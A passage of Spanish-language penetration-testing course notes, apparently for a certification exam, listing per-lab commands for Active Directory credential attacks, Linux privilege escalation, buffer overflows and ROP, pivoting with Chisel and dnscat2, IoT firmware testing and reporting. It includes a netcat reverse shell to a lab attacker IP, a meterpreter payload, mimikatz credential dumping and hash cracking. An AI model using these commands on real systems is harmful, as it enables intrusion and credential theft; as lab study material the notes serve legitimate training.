- **Ex.4 – Enumeración con PowerView:** `Import-Module .\PowerView.ps1`, `Get-NetUser` (revisar `useraccountcontrol` para pre-auth / AS-REP roasting).
- **Ex.6 – Nmap + NetExec:** `sudo nmap -p 389 -T4 -A 192.168.177.0/24`; NetExec (nxc) para brute-force SMB y acceso a shares del DC.
- **Ex.7 – Unconstrained Delegation:** `set-executionpolicy Bypass`, `Import-Module .\Powerview.ps1`, enumerar equipos con delegación sin restricción.
- **Ex.8 – Pass-the-Hash:** `privilege::debug`, `token::elevate`, `sekurlsa::msv`; `sekurlsa::pth /user:kevin /domain:lpt.com /ntlm:<hash> /run:"nc64.exe -e cmd.exe 192.168.177.18 444"` + `nc -lvp 444`.
- **Ex.9 – Pass-the-Ticket:** `sekurlsa::tickets /export`, luego `kerberos::ptt <ticket.kirbi>`; `psexec.exe \\windows11 cmd.exe`.
- **Ex.10 – Overpass-the-Hash:** `sekurlsa::logonpasswords`, `sekurlsa::pth /user:Administrator /domain:LPT.com /sha1:<SHA1>`, luego con `/aes256:<AES256>`.
- **Ex.11 – Credenciales cacheadas:** payload `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.177.18 LPORT=9999 -f exe -o reverse.exe`; subir PowerView y mimikatz al meterpreter (`upload ...`), `sekurlsa::logonPasswords`, crackear con `hashcat -m 1000 -a 0 ntlm.txt /usr/share/wordlists/rockyou.txt`.

Nota: casi todos los ataques AD requieren **credenciales + acceso a una máquina del dominio**. Golden/Silver Ticket se forjan con mimikatz (`kerberos::golden` / `kerberos::silver`).

## Módulo 8 — Linux Exploitation y escalada de privilegios

**Acceso y escaneo de vulnerabilidades:**

| Comando | Descripción |
| --- | --- |
| `ssh ubuntu@192.168.0.51` | Conexión SSH al objetivo |
| `nmap -sV --script=vuln 192.168.0.51` | Escaneo de vulnerabilidades (NSE) |
| `searchsploit vsftpd` / `searchsploit screen 4.5.0` | Busca exploits del servicio/binario |

**Enumeración para escalada:**

| Comando | Descripción |
| --- | --- |
| `sudo -l` | Comandos que el usuario puede correr como sudo |
| `chmod 755 linpeas.sh && ./linpeas.sh` | Enumera servicios/binarios vulnerables |
| `python3 ./suid3num.py` | Detecta binarios con bit SUID explotables |
| `find / -perm -4000 -type f 2>/dev/null` | Busca binarios SUID manualmente |

Flujo típico del lab: LinPEAS/SUID3NUM detectan SUID sospechosos → `searchsploit` encuentra el exploit (p. ej. GNU Screen 4.5.0) → se compila y ejecuta para obtener root. También repasa capabilities (`getcap -r / 2>/dev/null`), cron jobs y variables PATH.

### Labs del módulo (comandos por ejercicio)

- **Ex.1 – Recon y vuln assessment con IA:** generar/correr script Python de reconocimiento; `nmap -sV --script=vuln 192.168.0.51`.
- **Ex.2 – Buscar SUID/SGID:** `ssh ubuntu@192.168.0.51`, `uname -r ; cat /etc/issue`, `find / -type f -perm -4000 2>/dev/null` (SUID), `find / -type f -perm -2000 2>/dev/null` (SGID).
- **Ex.3 – VSFTPD + enumeración:** `nmap -sV --script=vuln 192.168.0.51`, `searchsploit vsftpd`; en Metasploit `use exploit/unix/ftp/vsftpd_234_backdoor`, `set RHOSTS 192.168.0.51`, `run`; subir y correr `chmod 755 ./LinEnum.sh && ./LinEnum.sh`.
- **Ex.4 – Acceso y enumeración con IA:** prompts de IA para generar el script de explotación/enumeración.
- **Ex.5/6 – GTFOBins:** consultar gtfobins.github.io para abusar binarios con SUID/sudo (p. ej. `find`, `vim`, `less`, `nmap`) y obtener shell; `GTFO` para buscar binarios.
- **Ex.7 – GNU Screen 4.5.0 (LPE):** `chmod 755 linpeas.sh && ./linpeas.sh`, `searchsploit screen 4.5.0`; compilar y ejecutar el exploit para root.
- **Ex.8 – Misconfiguraciones con IA:** `sudo -l`, `python3 ./suid3num.py`; prompts de IA para detectar vías de escalada.

## Módulo 9 — Reverse Engineering, Fuzzing y Binary Exploitation

**Análisis estático del binario:**

| Comando | Descripción |
| --- | --- |
| `strings <bin>` | Extrae cadenas legibles |
| `xxd <bin>` | Volcado hexadecimal |
| `rabin2 -z <bin>` | Cadenas de la sección .data |
| `file <bin>` / `file -i <bin>` | Tipo y MIME del binario |
| `readelf -h <bin>` | Cabecera ELF |
| `readelf -l <bin>` / `-S` / `-s` | Program headers / secciones / símbolos |
| `readelf -x .text <bin>` | Volcado hex de .text |
| `objdump -d <bin>` | Desensambla |
| `objdump -d -M intel <bin>` | Desensambla en sintaxis Intel |
| `objdump -M intel --start-address=0x4005f6 -d <bin>` | Desensambla desde una dirección |

**Análisis dinámico / debugging:**

| Comando | Descripción |
| --- | --- |
| `radare2 <bin>` (luego `?`, `aaa`, `pdf`) | Framework de RE |
| `gdb <bin>` → `disassemble main` | Debugger; desensambla main |
| `gdb -q <bin>` | Modo silencioso |
| `x/s $rip` | Examina el registro RIP como string |
| `ltrace <bin>` / `strace <bin>` | Traza llamadas a librerías / syscalls |
| `valgrind -q <bin>` | Detecta errores de memoria |

**Buffer overflow (offset del EIP/RIP):**

- En gdb (plugin): `pattern_create 400 in.txt`, luego `r < in.txt`, y `pattern_offset 0x41413741` para hallar el offset.
- Compilar vulnerable: `gcc -o stack_gdb -g -z execstack -fno-stack-protector stack.c`
- Ret2libc: `gcc -fno-stack-protector -z noexecstack -g -o retlib_gdb retlib.c`

**ROP / shellcode:**

- Buscar gadgets `ret`: `objdump -d /lib/x86_64-linux-gnu/libc.so.6 | grep -B5 ret`
- Shellcode a hex: `echo -n /bin/sh | xxd -p`
- Inyectar en variable de entorno: `export HACK=$(python -c 'print "\x31\xc0..."')`

**Protecciones y fuzzing:**

| Comando | Descripción |
| --- | --- |
| `checksec <bin>` | Canary, NX, PIE/ASLR, RELRO |
| `gcc -fsanitize=address -ggdb -o test test.c` | Compila con AddressSanitizer (ASAN) |
| AFL (American Fuzzy Lop) | Fuzzing guiado por cobertura |
| `nc localhost 9999` | Conecta a un servicio para fuzzear (p. ej. enviar `HELP`) |

Herramientas GUI: **Ghidra** (decompilador) y **edb** (debugger). Recuerda: PIE implementa ASLR; NX marca la pila como no ejecutable.

### Labs del módulo (comandos por ejercicio)

- **Ex.1 – Binary analysis (Linux):** `strings <bin>`, `xxd <bin>`, `rabin2 -z <bin>`, `radare2 <bin>` (`aaa`, `pdf`), `gdb <bin>` + `disassemble main`, `objdump -d [-M intel] <bin>`.
- **Ex.2 – Binary analysis (64-bit):** `readelf -h/-l/-S/-s <bin>`, `readelf -x .text <bin>`, `readelf -a -W <bin>`; Python para manipular strings.
- **Ex.3 – Metodología de análisis:** `file -i <bin>`, `gdb` + `x/s $rip`, `edb`, `strace <bin>`, `ltrace <bin>`.
- **Ex.4 – Análisis avanzado:** `objdump -M intel --start-address=0x4005f6 -d overlap`.
- **Ex.5 – Buffer Overflow (32-bit):** `gcc -o stack_gdb -g -z execstack -fno-stack-protector stack.c`; en gdb `pattern_create 400 in.txt`, `r < in.txt`, `pattern_offset 0x41413741`.
- **Ex.6 – Ret2libc (bypass NX):** `gcc -fno-stack-protector -z noexecstack -g -o retlib_gdb retlib.c`; gadgets: `objdump -d /lib/x86_64-linux-gnu/libc.so.6 | grep -B5 ret`; `echo -n /bin/sh | xxd -p`.
- **Ex.7 – Exploit en 64-bit:** script Python que arma el payload (`export HACK=$(python -c 'print "\x31\xc0..."')`).
- **Ex.8 – ROP fundamental:** `objdump -d ropshell | sed -n '/needle0/,/needle1/p'`; `((cat ropshell ; printf %080d 0 ; echo $a) | xxd -r -p ; cat) | ./ropshell`.
- **Ex.9 – Kernel ROP + ROPgadget:** `cd ROPgadget`, `./ROPgadget.py --binary ~/Downloads/vmlinux > ~/ropgadget`; buscar gadgets (`pop rdi; ret`).
- **Ex.11 – RE con debuggers:** gdb / edb / Ghidra (decompilación; main en `0x401310`).
- **Ex.12 – Fuzzing con zzuf:** `zzuf -s 0:1000000 -c -C 0 -q -T 3 objdump -x win9x.exe`; reproducir crash: `zzuf -r 0.004 -s 16915 < win9x.exe > crash.exe` (segfault = signal 11).
- **Ex.13 – Stack BOF con ASAN:** `gcc -fsanitize=address -ggdb -o test test.c`.
- **Ex.14/15 – Fuzzing con AFL (+ Capstone):** `sudo sysctl kernel.randomize_va_space=0`, `echo core > /proc/sys/kernel/core_pattern`; compilar con `afl-gcc` (p. ej. `gcc -fno-stack-protector -z execstack ...` → `afl-gcc`), luego `afl-fuzz -i testcases -o findings -- ./binary` (crash = signal 11).
- **Ex.16 – Más de ASAN:** `checksec <bin>` para ver canary/NX/PIE/RELRO.
- **Ex.17 – Fuzzing con Peach:** definir un *Peach Pit* (XML con DataModel/StateModel) y lanzar el fuzzer sobre el objetivo.

## Módulo 10 — Movimiento lateral y pivoting

**Pivoting con Metasploit:**

| Comando | Descripción |
| --- | --- |
| `service postgresql start` + `msfconsole` | Inicia BD y consola |
| `search ssh_login` | Módulo de login SSH |
| `sessions -l` | Lista sesiones activas |
| `ipconfig` (en meterpreter) | Revela interfaces/subredes internas |
| `background` | Envía la sesión al fondo |
| `route add 10.1.1.0/24 2` | Añade ruta a la 2ª subred vía la sesión 2 |
| `nmap 192.168.0.100` | Escanea la nueva red a través del pivote |

**HTTP tunneling con Chisel:**

| Comando | Descripción |
| --- | --- |
| `curl https://i.jpillora.com/chisel! \| bash` | Instala Chisel en ambas máquinas |
| `sudo chisel server -p 80 --reverse` | Servidor Chisel (reverse) en el atacante |
| `chisel client <IP_atacante>:80 R:2222:127.0.0.1:22` | Cliente: reenvía SSH de la víctima al puerto 2222 |
| `ssh -p 2222 bob@127.0.0.1` | SSH a la víctima a través del túnel HTTP |

Idea clave: encapsular tráfico no-HTTP (SSH) dentro de HTTP/HTTPS para evadir firewalls que solo permiten 80/443. Captura el tráfico del túnel con Wireshark (`eth0`).

### Labs del módulo (comandos por ejercicio)

- **Ex.1 – Pivoting con Metasploit:** `service postgresql start` + `msfconsole`; `search ssh_login`; tras obtener meterpreter, `ipconfig` (ver subredes), `background`, `route add 10.1.1.0/24 2`; luego `nmap 192.168.0.100` a través del pivote.
- **Ex.2 – DNS tunneling con dnscat2:** `nmap 192.168.0.100`; en Parrot `sudo dnscat2-server` (verificar versión con `--version`); en la víctima el `dnscat2-client` (mismas versiones); monitorear con Wireshark (filtro `dns`) y obtener shell por el túnel DNS.
- **Ex.3 – HTTP tunneling con Chisel:** `curl https://i.jpillora.com/chisel! | bash` (en ambas), `sudo chisel server -p 80 --reverse` (atacante), `chisel client <IP>:80 R:2222:127.0.0.1:22` (víctima), `ssh -p 2222 bob@127.0.0.1`.

## Módulo 11 — IoT Penetration Testing

**Análisis y emulación de firmware (FIRMADYNE):**

| Comando | Descripción |
| --- | --- |
| `binwalk <firmware>` | Analiza y extrae el sistema de archivos del firmware |
| `sudo python3 scripts/tar2db.py -i 1 -f images/1.tar.gz` | Carga el filesystem en la BD |
| `sudo bash scratch/1/run.sh` | Emula el firmware (crea TAP + ruta) |
| `sudo python3 analyses/webAccess.py 1 192.168.0.100 log.txt` | Prueba acceso web al firmware emulado |
| `sudo python3 analyses/runExploits.py -t 192.168.0.100 -o exploits/exploit -e x` | Ejecuta exploits contra el firmware |

**Protocolos IoT / médicos (DICOM) y descubrimiento:**

| Comando | Descripción |
| --- | --- |
| `nmap -sV -p 4242 --script dicom-ping <IP>` | Detecta servidor DICOM |
| `sudo python pholus3.py eth0 -rq -stimeout 10` | Descubrimiento mDNS |
| `sudo python pholus3.py eth0 -afre -stimeout 1000` | Ataque/consultas mDNS |
| `wireshark` (+ dissector Lua) | Analiza tráfico DICOM |

También repasa: análisis de radio (SDR), protocolos seriales (UART/`minicom`), y enumeración SNMP (`snmpwalk`, `onesixtyone`).

### Labs del módulo (comandos por ejercicio)

- **Ex.1 – Firmware (FIRMADYNE):** `man binwalk` y `binwalk <firmware>` (extraer filesystem); `sudo python3 scripts/tar2db.py -i 1 -f images/1.tar.gz`; `sudo bash scratch/1/run.sh` (emular); `sudo python3 analyses/webAccess.py 1 192.168.0.100 log.txt`; `sudo python3 analyses/runExploits.py -t 192.168.0.100 -o exploits/exploit -e x`.
- **Ex.2 – Dissector Lua para DICOM:** `wireshark` (Help → About: verificar Lua; Analyze → Enabled Protocols); definir campos con `ProtoField` y registrar el dissector; analizar `DICOM_C-ECHO-echoscu.pcap`.
- **Ex.3 – Nmap DICOM:** `nmap -sV -p 4242 --script dicom-ping <IP>` (scripts en `/usr/share/nmap/scripts`).
- **Ex.4 – UPnP/mDNS (pholus3):** `sudo python pholus3.py eth0 -rq -stimeout 10` (descubrimiento) y `sudo python pholus3.py eth0 -afre -stimeout 1000` (consultas/ataque); capturar en Wireshark.

## Módulo 12 — Report Writing y acciones post-test

El reporte vale puntos en el examen: documenta cada hallazgo con evidencia (capturas), impacto, nivel de riesgo (CVSS) y remediación.

| Herramienta / acción | Descripción |
| --- | --- |
| **Dradis** | Framework de colaboración y generación de reportes |
| Importar salida en Dradis | Subir output con el plugin `Dradis::Plugins::Nmap` (y otros) |
| Estructura del reporte | Resumen ejecutivo, alcance, metodología, hallazgos, evidencias, remediación |

**Acciones post-testing (limpieza):**

- Eliminar payloads, webshells y archivos subidos a los objetivos.
- Borrar usuarios/cuentas creados durante las pruebas.
- Restaurar configuraciones alteradas (p. ej. reglas de firewall, `iptables`, RDP).
- Limpiar logs y artefactos según el alcance acordado.
- Confirmar que no quedan accesos persistentes (backdoors, tareas programadas, claves SSH).

### Labs del módulo (comandos por ejercicio)

- **Ex.1 – Reportes con Dradis:** iniciar Dradis; importar salidas con el plugin correspondiente (p. ej. `Dradis::Plugins::Nmap`, y otros para Nessus, etc.); organizar hallazgos por nodo y generar el reporte final. El autor del ejercicio figura como "John".
